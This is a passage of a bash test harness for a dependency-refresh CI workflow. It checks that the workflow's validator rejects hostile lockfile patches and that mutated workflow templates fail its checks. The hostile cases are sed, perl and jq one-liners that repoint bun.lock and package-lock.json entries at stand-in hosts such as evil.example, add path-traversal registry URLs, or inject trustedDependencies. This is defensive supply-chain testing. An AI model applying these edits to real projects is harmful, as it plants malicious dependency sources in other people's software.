        'a bun.lock workspace range that is an archive name@@a refresh does not write@@sed "s|\"is-number\": \"6.0.0\"|\"is-number\": \"x.TGZ\"|" web/bun.lock > web/p.tmp && mv web/p.tmp web/bun.lock'
        'a package-lock.json resolved under a registry path the base lacks@@outside the base lockfile@@jq ".packages[\"node_modules/chalk\"].resolved=\"https://registry.npmjs.org/evil-prefix/chalk/-/chalk-4.0.0.tgz\"" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json'
        'a bun.lock second member riding on a tuple line@@a refresh does not write@@perl -pi -e "s|^(    \"kind-of\": \[).*|    \"kind-of\": [\"kind-of\@6.0.2\", \"\", {}, \"sha512-CCCC\"], \"left-pad\": [\"left-pad\@evil/left-pad#abc\", {}, \"evil-left-pad-abc\"],|" web/bun.lock'
        'a bun.lock second member in scp-like form@@a refresh does not write@@perl -pi -e "s|^(    \"kind-of\": \[).*|    \"kind-of\": [\"kind-of\@6.0.2\", \"\", {}, \"sha512-CCCC\"], \"left-pad\": [\"left-pad\@git\@github.com:evil/left-pad.git#abc\", {}, \"abc\"],|" web/bun.lock'
        'a bun.lock second member wrapped in comments@@a refresh does not write@@perl -pi -e "s|^(    \"kind-of\": \[).*|    \"kind-of\": [\"kind-of\@6.0.2\", \"\", { /* \" */ }, \"sha512-CCCC\"], \"left-pad\": [\"left-pad\@evil/left-pad#abc\", { /* \" */ }, \"evil-left-pad-abc\"],|" web/bun.lock'
        'a bun.lock line comment@@cannot be read exactly@@echo "    // a line comment" >> web/bun.lock'
        'a bun.lock string written with a JSON escape that decodes to the base value@@cannot be read exactly@@perl -pi -e "s|\"is-number\": \"6.0.0\"|\"is-number\": \"6\x5cu002e0.0\"|" web/bun.lock'
        'a bun.lock line with an odd number of quotes@@cannot be read exactly@@echo "    \"" >> web/bun.lock'
        'a bun.lock repeating a key@@repeats a key@@perl -pi -e "s|^(    \"kind-of\": \[.*)|\$1\n\$1|" web/bun.lock'
        'a bun.lock tuple naming a registry word@@a refresh does not write@@perl -pi -e "s|\"kind-of\@6.0.3\", \"\"|\"kind-of\@6.0.3\", \"x\"|" web/bun.lock'
        'a bun.lock registry tuple with three elements@@a refresh does not write@@perl -pi -e "s|^(    \"kind-of\": \[).*|    \"kind-of\": [\"kind-of\@6.0.3\", \"\", {}],|" web/bun.lock'
        'a bun.lock registry tuple with five elements@@a refresh does not write@@perl -pi -e "s|sha512-BBBB\"\]|sha512-BBBB\", \"x\"]|" web/bun.lock'
        'a bun.lock registry tuple whose last element is not a hash@@a refresh does not write@@perl -pi -e "s|sha512-BBBB|a b|" web/bun.lock'
        'a bun.lock gaining trustedDependencies@@top-level keys other than@@perl -pi -e "s|^(  \"lockfileVersion\": 1,)|\$1\n  \"trustedDependencies\": [\"evil\"],|" web/bun.lock'
        'a bun.lock gaining overrides@@top-level keys other than@@perl -pi -e "s|^(  \"lockfileVersion\": 1,)|\$1\n  \"overrides\": { \"kind-of\": \"1.0.0\" },|" web/bun.lock'
        'a bun.lock gaining a workspace@@a workspace was added or removed@@perl -pi -e "s|^(  \"workspaces\": \{)|\$1\n    \"evil\": { \"name\": \"evil\" },|" web/bun.lock'
        'a bun.lock workspace gaining a bin field@@field bin changed@@perl -pi -e "s|^(      \"name\": \"web\",)|\$1\n      \"bin\": \"x\",|" web/bun.lock'
        'a bun.lock workspace name that is a path@@workspace "" name@@perl -pi -e "s|\"name\": \"web\"|\"name\": \"evil/x/y\"|" web/bun.lock'
        'a bun.lock lockfileVersion that is huge@@is not a small whole number@@perl -pi -e "s|\"lockfileVersion\": 1,|\"lockfileVersion\": 99999,|" web/bun.lock'
        'a bun.lock git source repointed@@a refresh does not write@@perl -pi -e "s|gitlab:example/gitdep|gitlab:evil/gitdep|" web/bun.lock'
        'a bun.lock key taking the base git source@@a refresh does not write@@perl -pi -e "s|kind-of\@6.0.3\"|kind-of\@gitlab:example/gitdep#abc1234\"|" web/bun.lock'
        'a bun.lock git tuple changing arity@@a refresh does not write@@perl -pi -e "s|, \"sha512-GGGG\"\]|]|" web/bun.lock'
        'a bun.lock git tuple changing an element type@@a refresh does not write@@perl -pi -e "s|\"example-gitdep-abc1234\"|{}|" web/bun.lock'
        'a bun.lock git tuple with a slash in the id@@a refresh does not write@@perl -pi -e "s|\"example-gitdep-abc1234\"|\"evil/x\"|" web/bun.lock'
        'a bun.lock git fragment with a slash@@a refresh does not write@@perl -pi -e "s|gitdep#abc1234|gitdep#abc/x|" web/bun.lock'
        'a package-lock.json dependency map naming owner/repo@@names a source inside a dependency map@@jq ".packages[\"node_modules/chalk\"].dependencies={\"y\":\"evil/y\"}" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json'
        'a package-lock.json dependency map naming a github source@@names a source inside a dependency map@@jq ".packages[\"node_modules/chalk\"].dependencies={\"y\":\"github:evil/y\"}" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json'
        'a package-lock.json dependency map naming a tarball URL@@names a source inside a dependency map@@jq ".packages[\"node_modules/chalk\"].dependencies={\"y\":\"https://evil.example/y.tgz\"}" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json'
        'a package-lock.json dependency map naming a git+ssh source@@names a source inside a dependency map@@jq ".packages[\"node_modules/chalk\"].dependencies={\"y\":\"git+ssh://git@evil.example/y.git\"}" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json'
        'a package-lock.json with its packages object deleted@@no packages object@@jq "del(.packages)" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json'
        'a package-lock.json resolved with a dot-dot name@@outside the base lockfile@@jq ".packages[\"node_modules/chalk\"].resolved=\"https://registry.npmjs.org/../-/evil-1.0.0.tgz\"" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json'
        'a package-lock.json resolved with backslashes in the file segment@@outside the base lockfile@@jq ".packages[\"node_modules/chalk\"].resolved=\"https://registry.npmjs.org/chalk/-/..\\\\..\\\\evil\\\\chalk-4.0.0.tgz\"" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json'
        'a package-lock.json resolved with a backslash in the name segment@@outside the base lockfile@@jq ".packages[\"node_modules/chalk\"].resolved=\"https://registry.npmjs.org/ch\\\\alk/-/chalk-4.0.0.tgz\"" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json'
        'a package-lock.json resolved with a backslash in the scope segment@@outside the base lockfile@@jq ".packages[\"node_modules/chalk\"].resolved=\"https://registry.npmjs.org/@sc\\\\ope/chalk/-/chalk-4.0.0.tgz\"" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json'
        'a package-lock.json resolved with a backslash in the registry path@@outside the base lockfile@@jq ".packages[\"node_modules/chalk\"].resolved=\"https://registry.npmjs.org/a\\\\b/chalk/-/chalk-4.0.0.tgz\"" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json'
        'a package-lock.json resolved with a single dot as the file@@outside the base lockfile@@jq ".packages[\"node_modules/chalk\"].resolved=\"https://registry.npmjs.org/chalk/-/.\"" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json'
        'a package-lock.json resolved with a double dot as the file@@outside the base lockfile@@jq ".packages[\"node_modules/chalk\"].resolved=\"https://registry.npmjs.org/chalk/-/..\"" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json'
        'a bun.lock git tuple gaining a trailing null@@a refresh does not write@@perl -pi -e "s|\"sha512-GGGG\"\]|\"sha512-GGGG\", null]|" web/bun.lock'
        'a bun.lock workspace version that is not a version@@workspace "" version@@perl -pi -e "s|^(      \"name\": \"web\",)|\$1\n      \"version\": \"1 2\",|" web/bun.lock'
        'a bun.lock packages that is not an object@@packages is not an object@@perl -0pi -e "s|\"packages\": \{.*\n  \}\n\}|\"packages\": []\n}|s" web/bun.lock'
        'a bun.lock workspaces that is not an object@@workspaces is not an object@@perl -0pi -e "s|\"workspaces\": \{.*?\n  \},\n|\"workspaces\": [],\n|s" web/bun.lock'
    )
    # The counts the header refers to are printed, derived from this file, so
    # they cannot drift: the arrays, the invocations below, the mutant lines.
    if [ "$MUT_SHARD" -eq 0 ] && [ "$in_mut" -eq 0 ]; then
        local n_root n_repo n_ok n_nojq
        n_root="$(grep -c 'vreject "\$validate" "\$root"' "$0")"
        n_repo="$(grep -c 'vreject "\$validate" "\$legacy"' "$0")"
        n_ok="$(grep -c 'vaccept "\$validate"' "$0")"
        n_nojq="$(grep -c 'cc_want "a patch with no jq on PAT[H]"' "$0")"
        printf 'hostile cases: %d rejected (%d path-level and %d content in the arrays, %d on a root lane, %d on a version 1 lockfile), %d benign, %d no-jq; mutants: %d mutate_content, %d mutate\n' \
            $((${#legacy_cases[@]} + ${#cases[@]} + n_root + n_repo)) "${#legacy_cases[@]}" "${#cases[@]}" "$n_root" "$n_repo" "$n_ok" "$n_nojq" \
            "$(grep -c '^mutate_content ' "$0")" "$(grep -c '^mutate ' "$0")" > "$WORK/hostile.counts"
    fi
    local c name reason script kind
    for kind in legacy content; do
        local -a arr=()
        if [ "$kind" = legacy ]; then arr=("${legacy_cases[@]}"); else arr=("${cases[@]}"); fi
        # The legacy cases are the path-level ones (every mutation of any
        # template line re-runs them); the rest are the content cases.
        for c in "${arr[@]}"; do
            name="${c%%@@*}"; reason="${c#*@@}"; script="${reason#*@@}"; reason="${reason%%@@*}"
            cc_want "$name" "$kind" || continue
            vreject "$validate" "$base" "$lanes4" "$name" "$reason" "$script" || rc=1
        done
    done
    # A root bun lane (object-form workspaces, a recursive glob, a negation).
    if cc_want "a .github/**/package.json under a root bun lane" content; then
        vreject "$validate" "$root" "bun:/" "a .github/**/package.json under a root bun lane" "under .github/" \
            'echo " " >> .github/tools/package.json' || rc=1
    fi
    local legacy="$WORK/h-legacy"
    if cc_want "a version 1 lockfile staying at version 1" content; then
        rm -rf "$legacy"; legacy_repo "$legacy"
        vreject "$validate" "$legacy" "npm:/" "a version 1 lockfile staying at version 1" "lockfileVersion 1 (base 1)" \
            'sed "s/4.0.0/4.0.1/g" package-lock.json > p.tmp && mv p.tmp package-lock.json' || rc=1
    fi
    if cc_want "a workspace member the base manifest excludes" content; then
        vreject "$validate" "$root" "bun:/" "a workspace member the base manifest excludes" "excludes" \
            'echo " " >> other/package.json' || rc=1
    fi
    # What a real refresh makes must still apply: versions moved inside the
    # maps and the lockfiles, on every lane type and both workspace forms.
    if cc_want "versions bumped on every lane type" content; then vaccept "$validate" "$base" "$lanes4" "versions bumped on every lane type" \
        "Cargo.lock app/pubspec.lock app/pubspec.yaml tools/package-lock.json tools/package.json web/bun.lock web/package.json web/pkg/package.json" \
        'jq ".dependencies[\"is-number\"]=\"7.0.0\" | .dependencies[\"left-pad\"]=\"^1.3.0\" | .devDependencies[\"kind-of\"]=\"=6.0.5\"" web/package.json > web/p.tmp && mv web/p.tmp web/package.json
         echo " " >> web/pkg/package.json
         sed "s/6\.0\.0/7.0.0/; s/sha512-AAAA/sha512-CCCC/" web/bun.lock > web/p.tmp && mv web/p.tmp web/bun.lock
         jq ".dependencies.chalk=\"^4.1.2\" | .dependencies.aliased=\"npm:left-pad@^1.3.0\" | .devDependencies.mocha=\"~10.8.0\"" tools/package.json > tools/p.tmp && mv tools/p.tmp tools/package.json
         jq ".packages[\"node_modules/chalk\"].version=\"4.1.2\" | .packages[\"node_modules/chalk\"].resolved=\"https://registry.npmjs.org/chalk/-/chalk-4.1.2.tgz\" | .packages[\"node_modules/chalk\"].integrity=\"sha512-bb\" | .packages[\"node_modules/new\"]={\"version\":\"1.0.0\",\"resolved\":\"https://registry.npmjs.org/new/-/new-1.0.0.tgz\",\"funding\":{\"url\":\"https://opencollective.com/new\"}}" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json
         sed "s/http: ^1.0.0/http: ^1.2.0/; s/version: ^0.18.0/version: ^0.19.0/; s/lints: ^3.0.0/lints: ^3.0.1  # bumped/" app/pubspec.yaml > app/p.tmp && mv app/p.tmp app/pubspec.yaml
         sed "s/version: \"1.0.0\"/version: \"1.2.0\"/; s/sha256: \"aa\"/sha256: \"bb\"/" app/pubspec.lock > app/p.tmp && mv app/p.tmp app/pubspec.lock
         sed "s/version = \"1.0.0\"/version = \"1.0.5\"/; s/#abc123/#def456/; s/checksum = \"aa\"/checksum = \"bb\"/" Cargo.lock > p.tmp && mv p.tmp Cargo.lock' || rc=1; fi
    if cc_want "versions bumped under a root lane with object-form workspaces" content; then vaccept "$validate" "$root" "bun:/" "versions bumped under a root lane with object-form workspaces" \
        "bun.lock package.json packages/a/package.json" \
        'jq ".dependencies.a=\"^1.2.0\"" package.json > p.tmp && mv p.tmp package.json
         jq ".dependencies.b=\"^1.5.0\"" packages/a/package.json > p.tmp && mv p.tmp packages/a/package.json
         sed "s/a@1.0.0/a@1.2.0/; s/sha512-AAAA/sha512-CCCC/" bun.lock > p.tmp && mv p.tmp bun.lock' || rc=1; fi
    local realb="$WORK/h-real"
    if cc_want "versions bumped as real bun, npm, cargo and pub files" content; then
        rm -rf "$realb"; real_repo "$realb"
        vaccept "$validate" "$realb" "bun:/rbun npm:/rnpm cargo:/rcargo pub:/rpub bun:/rbunws bun:/rbunsrc npm:/rnpmscopes" "versions bumped as real bun, npm, cargo and pub files" \
            "rbun/bun.lock rbun/package.json rbunsrc/bun.lock rbunws/bun.lock rbunws/package.json rbunws/packages/a/package.json rbunws/packages/b/package.json rnpm/package-lock.json rnpm/package.json rnpmscopes/package-lock.json rcargo/Cargo.lock rpub/pubspec.lock rpub/pubspec.yaml" \
            "for t in bun npm cargo pub bunsrc npmscopes; do for f in \"$FIX/real/\$t/after\"/*.txt; do cp \"\$f\" \"r\$t/\$(basename \"\${f%.txt}\")\"; done; done
             w=rbunws; f=\"$FIX/real/bunws/after\"
             cp \"\$f/bun.lock.txt\" \$w/bun.lock; cp \"\$f/package.json.txt\" \$w/package.json
             cp \"\$f/a.package.json.txt\" \$w/packages/a/package.json; cp \"\$f/b.package.json.txt\" \$w/packages/b/package.json" || rc=1
    fi
    # jq is the one tool the content checks cannot do without: with none on
    # PATH the step must reject, not guess.
    local emptybin="$WORK/nojq-bin" p="$WORK/vp.patch" d out
    mkdir -p "$emptybin"
    if ! cc_want "a patch with no jq on PATH" content; then
        :
    elif vpatch "$base" 'echo " " >> web/bun.lock' "$p"; then
        d="$WORK/h-nojq"; rm -rf "$d" "$d.tmp"; git clone -q "$base" "$d"
        mkdir -p "$d.tmp/deps-cadence-in"; cp "$p" "$d.tmp/deps-cadence-in/cadence.patch"
        if out="$(cd "$d" && env PATH="$emptybin" RUNNER_TEMP="$d.tmp" LANES="$lanes4" "$BASH" --noprofile --norc -eo pipefail "$validate" 2>&1)"; then
            echo "the validate step ACCEPTED a patch with no jq on PATH"; rc=1
        elif ! grep -q '::error::Rejected the refresh patch: jq is required' <<<"$out"; then
            echo "no jq on PATH did not reject with the jq message: $(tail -n1 <<<"$out")"; rc=1
        elif [ -n "$(git -C "$d" status --porcelain)" ]; then
            echo "no jq on PATH was rejected only AFTER changing the tree"; rc=1
        fi
    else
        echo "the no-jq case produced no patch (fixture broken)"; rc=1
    fi
    return "$rc"
}

echo "deps-cadence policy:"
for f in "$TRIGGER" "$IMPL"; do
    [ -r "$f" ] || { bad "missing template: $f"; exit 1; }
done
for f in plain workspaces color no-lockfile; do
    [ -r "$FIX/bun-outdated-$f.txt" ] || { bad "missing fixture bun-outdated-$f.txt"; exit 1; }
done

if out="$(check "$TRIGGER" "$IMPL")"; then
    if [ "$MUT_SHARD" -ne 0 ]; then :
    elif [ -r "$WORK/hostile.counts" ]; then ok "$(cat "$WORK/hostile.counts")"
    else bad "the gate wrote no case counts, so the header's claim cannot be checked"; fi
    ok "templates hold every rule (one credential, failing refresh fails, no --label, lane-only staging, local-only trigger, plain --auto, exact-pin report)"
else
    while IFS= read -r l; do bad "$l"; done <<<"$out"
fi

# --- mutations: each regression must fail the check ---------------------------------
# mutate <name> <target trigger|impl> <from> <to> — LITERAL replacement.
_mutate() {
    local name="$1" which="$2" src mt mi out
    MUT_WANT="${5-}"
    if [ "$which" = "trigger" ]; then src="$TRIGGER"; else src="$IMPL"; fi
    mt="$WORK/mut-trigger.yml"; mi="$WORK/mut-impl.yml"
    cp "$TRIGGER" "$mt"; cp "$IMPL" "$mi"
    local dst="$mi"; [ "$which" = "trigger" ] && dst="$mt"
    FROM="$3" TO="$4" perl -0pe 's/\Q$ENV{FROM}\E/$ENV{TO}/g' "$src" > "$dst"
    if cmp -s "$dst" "$src"; then
        bad "mutation ($name) changed nothing, so it proves nothing (template reworded?)"
    elif out="$(check "$mt" "$mi" 2>&1)"; then
        bad "mutation ($name) PASSED the check — the gate cannot catch it"
    elif [ -n "${5-}" ] && ! grep -qF -- "$5" <<<"$out"; then
        bad "mutation ($name) failed, but not for the expected reason ($5)"
    else
        ok "mutation ($name) fails the check"
    fi
    MUT_WANT=""
}

# Sharded (#567): only the owning process runs a mutation call; see the header.
mutate() { mut_mine || return 0; in_mut=1; _mutate "$@"; in_mut=0; }
# mutate_content: as mutate, but the content cases its needle names run too
# (hostile_checks), and only those.
mutate_content() { mut_mine || return 0; in_mut=1; CONTENT_ONLY="$5"; _mutate "$@"; CONTENT_ONLY=""; in_mut=0; }

APP='GH_TOKEN: ${{ steps.app_token.outputs.token }}'
mutate "setup-bun built-in cache left on (file arm)" impl $'          bun-version-file: \'{{BUN_VERSION_FILE}}\'\n          no-cache: true\n' $'          bun-version-file: \'{{BUN_VERSION_FILE}}\'\n' 'setup-bun step without'
mutate "setup-bun built-in cache left on (literal arm)" impl $'          bun-version: \'{{BUN_VERSION}}\'\n          no-cache: true\n' $'          bun-version: \'{{BUN_VERSION}}\'\n' 'setup-bun step without'
mutate "setup-node built-in cache left on (file arm)" impl $'          node-version-file: \'{{NODE_VERSION_FILE}}\'\n          package-manager-cache: false\n' $'          node-version-file: \'{{NODE_VERSION_FILE}}\'\n' 'setup-node step without'
mutate "setup-node built-in cache left on (literal arm)" impl $'          node-version: \'{{NODE_VERSION}}\'\n          package-manager-cache: false\n' $'          node-version: \'{{NODE_VERSION}}\'\n' 'setup-node step without'
mutate "setup-node cache switched on" impl 'package-manager-cache: false' 'package-manager-cache: true' 'setup-node step without'
mutate "flutter cache switched on" impl $'          flutter-version: ${{ steps.flutter_pin.outputs.version }}\n' $'          flutter-version: ${{ steps.flutter_pin.outputs.version }}\n          cache: true\n' 'step sets a cache input'
mutate "setup-bun no-cache set false" impl 'no-cache: true' 'no-cache: false' 'setup-bun step without'
mutate "setup-bun no-cache replaced by a nested list item" impl $'          no-cache: true\n' $'          extra:\n            - x\n' 'setup-bun step without'
# A list shallower than the steps (an indentless `paths:` list) must not leave
# the later steps unopened: count-free flutter fixture, then the same fixture
# against a copy of the lib with the previous boundary rule (must NOT be caught).
SHALLOW="$WORK/shallow-list.yml"
printf '%s\n' 'on:' '  pull_request:' '    paths:' "    - 'x'" 'jobs:' '  a:' '    steps:' \
    '      - uses: oven-sh/setup-bun@abc' '        with:' '          no-cache: true' \
    '      - uses: subosito/flutter-action@abc' '        with:' '          cache: true' > "$SHALLOW"
if out="$(builtin_cache_violations "$SHALLOW")" || ! grep -qF 'flutter step sets a cache input' <<<"$out"; then
    bad "shallow leading list hides a later flutter cache input"
else
    ok "shallow leading list does not hide a later step"
fi
OLDLIB="$WORK/lib-old-rule.sh"
perl -0pe 's/if \(open && ind\(\$0\) <= dash\) \{ fin\(\); open = 0 \}\n(\s+)if \(\$0 ~ \/\^\[\[:space:\]\]\*- \/ && !open\)/if (kind != "" && ind(\$0) <= dash) fin()\n$1if (\$0 ~ \/^[[:space:]]*- \/ && (!open || ind(\$0) <= dash))/' "$ROOT/scripts/lib-builtin-cache.sh" > "$OLDLIB"
# shellcheck source=/dev/null
if cmp -s "$OLDLIB" "$ROOT/scripts/lib-builtin-cache.sh"; then
    bad "mutation (previous boundary rule restored) changed nothing, so it proves nothing"
elif (. "$OLDLIB"; builtin_cache_violations "$SHALLOW" >/dev/null); then
    ok "mutation (previous boundary rule restored) is killed by the shallow-list fixture"
else
    bad "mutation (previous boundary rule restored) PASSED the check — the fixture cannot catch it"
fi
mutate "setup-bun renamed (zero steps classified)" impl 'uses: oven-sh/setup-bun@' 'uses: example/setup-bun-renamed@' 'expected 2 setup-bun steps'
mutate "setup-node renamed (zero steps classified)" impl 'uses: actions/setup-node@' 'uses: example/setup-node-renamed@' 'expected 2 setup-node steps'
mutate "setup-bun in the name-first form, cache left on" impl $'      - uses: oven-sh/setup-bun@0c5077e51419868618aeaa5fe8019c62421857d6 # v2.2.0\n        with:\n          bun-version-file: \'{{BUN_VERSION_FILE}}\'\n          no-cache: true\n' $'      - name: Set up bun\n        uses: oven-sh/setup-bun@0c5077e51419868618aeaa5fe8019c62421857d6 # v2.2.0\n        with:\n          bun-version-file: \'{{BUN_VERSION_FILE}}\'\n' 'setup-bun step without'
mutate "rust cache switched on" impl $'          toolchain: ${{ steps.rust_pin.outputs.toolchain }}\n' $'          toolchain: ${{ steps.rust_pin.outputs.toolchain }}\n          cache: true\n' 'step sets a cache input'
mutate "GITHUB_TOKEN fallback"       impl    "$APP" 'GH_TOKEN: ${{ steps.app_token.outputs.token || secrets.GITHUB_TOKEN }}'
mutate "PAT credential"              impl    "$APP" 'GH_TOKEN: ${{ secrets.DEPS_AUTOMATION_TOKEN }}'
mutate "trigger secrets: inherit"    trigger $'    secrets:\n      PLATFORM_WRITER_APP_CLIENT_ID: ${{ secrets.PLATFORM_WRITER_APP_CLIENT_ID }}\n      PLATFORM_WRITER_APP_PRIVATE_KEY: ${{ secrets.PLATFORM_WRITER_APP_PRIVATE_KEY }}' '    secrets: inherit'
mutate "refresh failure swallowed"   impl    '(cd "./$rel" && bun update --recursive --ignore-scripts)' '(cd "./$rel" && bun update --recursive --ignore-scripts) || true'
mutate "unknown ecosystem tolerated" impl    $'                echo "::error::LANES names \'$eco\', which has no refresh command here. Re-render with sassy-dog:setup-deps."\n                exit 1 ;;' $'                echo "::warning::skipping $eco"\n                continue ;;'
mutate "continue-on-error"           impl    $'        id: refresh\n' $'        id: refresh\n        continue-on-error: true\n'
mutate "--label on the PR"           impl    '--title "$title" --body-file' '--title "$title" --label dependencies --body-file'
mutate "git add -A"                  impl    'git add --pathspec-from-file="$work/stage.z" --pathspec-file-nul' 'git add -A'
mutate "bun lane stages its whole dir" impl  '":(glob)${prefix}**/package.json"' '":(glob)${prefix}**"'
mutate "non-local uses in trigger"   trigger 'uses: ./.github/workflows/deps-cadence-impl.yml' 'uses: octo-org/shared/.github/workflows/deps-cadence-impl.yml@v1'
mutate "schedule in the impl"        impl    $'on:\n  workflow_call:' $'on:\n  schedule:\n    - cron: "0 9 1 * *"\n  workflow_call:'
mutate "self-hosted runs-on"         impl    'runs-on: ubuntu-latest' 'runs-on: [self-hosted, linux, sassy-dog]'
mutate "runner as a render fact"     impl    'runs-on: ubuntu-latest' 'runs-on: {{RUNNER}}'
mutate "token in the push URL"       impl    $'git "${nohooks[@]}" -c credential.helper= \\\n            -c \'credential.helper=!f() { echo username=x-access-token; echo "password=$GH_TOKEN"; }; f\' \\\n            push "https://github.com/${GITHUB_REPOSITORY}.git"' 'git "${nohooks[@]}" push "https://x-access-token:${GH_TOKEN}@github.com/${GITHUB_REPOSITORY}.git"'
mutate "token expanded into argv"    impl    $'-c \'credential.helper=!f() { echo username=x-access-token; echo "password=$GH_TOKEN"; }; f\'' $'-c "credential.helper=!f() { echo username=x-access-token; echo password=$GH_TOKEN; }; f"'
mutate "global git config honoured"  impl    $'          export GIT_CONFIG_NOSYSTEM=1 GIT_CONFIG_GLOBAL=/dev/null\n' ''
mutate "hooks run on commit"         impl    'git "${nohooks[@]}" commit' 'git commit'
mutate "hooks run on branch switch"  impl    'git "${nohooks[@]}" switch' 'git switch'
MINT="$(sed -n '/^      - name: Mint GitHub App token$/,/^          private-key:/p' "$IMPL")"
mutate "App token minted early"      impl    $'      - name: Plan this month\'s run' "$MINT"$'\n\n      - name: Plan this month\'s run'
mutate "token minted in the refresh job" impl "      - name: $REFRESH_STEP" "$MINT"$'\n\n'"      - name: $REFRESH_STEP"
mutate "secrets in the refresh job"  impl    $'        id: refresh\n' $'        id: refresh\n        env:\n          KEY: ${{ secrets.PLATFORM_WRITER_APP_PRIVATE_KEY }}\n'
mutate "open-pr runs a package manager" impl "      - name: $VALIDATE_STEP"$'\n' $'      - name: Install dependencies\n        run: bun install --frozen-lockfile\n\n'"      - name: $VALIDATE_STEP"$'\n'
mutate "allowed paths widened (.github/ passes)" impl 'allowed+="^${p}package\\.json\$|^${p}bun\\.lock\$|"' 'allowed+=".*|"'
mutate "patch-path validation removed" impl  $'[[ "$path" =~ $allowed ]] || reject "$path is outside the lanes\' manifests, workspace members and lockfiles"' 'true'
# 10, content checks (#669). The needle of each is the NAME of the hostile (or
# benign) case that must catch it, so a mutant that is killed by some other case,
# or only by an error, does not count.
mutate_content "bun lane allows any package.json below it" impl 'allowed+="^${p}package\\.json\$|^${p}bun\\.lock\$|"' 'allowed+="^${p}(.*/)?package\\.json\$|^${p}bun\\.lock\$|"' 'a package.json outside the workspace globs'
mutate_content "workspaces object form not read" impl '(.packages // [])' '(.nothing // [])' 'rejected the benign patch'
mutate_content "workspaces array form not read" impl 'if type == "array" then .[] elif type == "object"' 'if type == "array" then empty elif type == "object"' 'rejected the benign patch'
mutate_content "workspace negation not enforced" impl 'reject "$path is a workspace member the base manifest excludes"' 'true' 'a workspace member the base manifest excludes'
mutate_content "workspace negation not read" impl 'if [ "${g:0:1}" = "!" ]; then' 'if false; then' 'a workspace member the base manifest excludes'
mutate_content ".github/ rule removed" impl 'reject "$path is under .github/, which no lane may change" ;;' 'true ;;' 'a .github/**/package.json under a root bun lane'
mutate_content "changed paths not collected for the content check" impl 'changed+=("$path")' 'true' 'a scripts change in a lane package.json'
mutate_content "a lane file with no content check allowed" impl 'cargo) allowed+="^${p}Cargo\\.lock\$|" ;;' 'cargo) allowed+="^${p}Cargo\\.(lock|toml)\$|" ;;' 'a Cargo.toml edit'
mutate "patch not applied to a throwaway index" impl '|| reject "it does not apply to the base commit"' '|| true' 'a patch that does not apply to the base commit'
mutate_content "jq presence not checked" impl 'command -v jq >/dev/null 2>&1 || reject "jq is required to read the manifests"' 'true' 'no jq on PATH'
mutate_content "manifest keys outside the dependency maps unchecked" impl '| if ($ch | length) > 0' '| if false' 'a scripts change in a lane package.json'
mutate_content "dependency key set unchecked" impl 'elif ($x | keys) != ($y | keys) then' 'elif false then' 'a dependency removed'
mutate_content "dependency map added or removed unchecked" impl 'if ($x | type) != ($y | type) then "\($m) was added, removed or changed type"' 'if false then "\($m) was added, removed or changed type"' 'a dependency map added'
mutate_content "any string accepted as a version range" impl 'def isrange: test("^[0-9A-Za-z.*^~<>=| _+-]*$") and (test("^\\.") | not) and (test("\\.(tgz|tar|tar\\.gz)$"; "i") | not);' 'def isrange: true;' 'a dependency repointed at a git URL'
mutate_content "registry alias target not compared" impl 'and ($was | alias).pre == ($now | alias).pre' 'and true' 'a registry alias retargeted'
mutate_content "non-string dependency value not refused" impl '($now | type) == "string"' 'true' 'a dependency value that is not a string'
mutate_content "invalid manifest JSON ignored" impl '|| reject "$path is not valid JSON"' '|| why=""' 'a manifest that is not JSON'
mutate_content "pubspec.yaml content unchecked" impl '|| reject "$path changes more than dependency version constraints"' '|| true' 'a pubspec.yaml change outside the dependency maps'
mutate_content "pubspec.yaml masks any value" impl 'if (val != "" && vers(val)) {' 'if (val != "") {' 'a pubspec.yaml dependency repointed at an inline git source'
mutate_content "pubspec.yaml masks the environment section" impl '/^(dependencies|dev_dependencies|dependency_overrides):/' '/^(dependencies|dev_dependencies|dependency_overrides|environment):/' 'a pubspec.yaml sdk constraint change'
mutate_content "pubspec.yaml nested version not masked" impl ' || /^    version:[[:space:]]/' '' 'rejected the benign patch'
mutate_content "package-lock.json resolved hosts unchecked" impl $'jq -r \'[.. | objects | select(has("resolved")) | .resolved | strings] | .[]\' "$2" | source_tokens' 'true' 'a package-lock.json resolving from a new host'
mutate_content "package-lock.json funding URLs read as sources" impl $'jq -r \'[.. | objects | select(has("resolved")) | .resolved | strings] | .[]\' "$2" | source_tokens' 'source_tokens < "$2"' 'rejected the benign patch'
mutate_content "bun.lock hosts unchecked" impl 'bun.lock)          source_tokens < "$2" ;;' 'bun.lock)          true ;;' 'a bun.lock naming a new registry'
mutate_content "git/github shorthand sources unchecked" impl $'printf \'%s\\n\' "$t" | grep -oE \'(^|[^A-Za-z0-9+.-])(github|gitlab|bitbucket|gist|file|link):\' | sed -E \'s/^[^a-z]//\' || true' 'true' 'a bun.lock with a github shorthand source'
mutate_content "pubspec.lock hosts unchecked" impl '{ source_tokens < "$2"; grep' '{ true; grep' 'a pubspec.lock hosted from a new host'
mutate_content "pubspec.lock source kinds unchecked" impl $'; grep -E \'^    source: \' "$2" | sed -E \'s/[[:space:]]+$//\' || true; }' '; }' 'a pubspec.lock gaining a path source'
mutate_content "Cargo.lock sources unchecked" impl $'{ source_tokens < "$2"; grep -E \'^source = \' "$2" | sed -E \'s/#.*$//; s/"$//\' || true; } | sort -u ;;' 'true ;;' 'a Cargo.lock with a new registry'
mutate_content "Cargo.lock revision kept in the source" impl $'sed -E \'s/#.*$//; s/"$//\'' $'sed -E \'s/"$//\'' 'rejected the benign patch'
mutate_content "lockfile scheme ignored" impl $'grep -oE \'[A-Za-z][A-Za-z0-9+.-]*://[^]"/[:space:],)}]*\' || true' $'grep -oE \'://[^]"/[:space:],)}]*\' || true' 'a package-lock.json resolving over http'
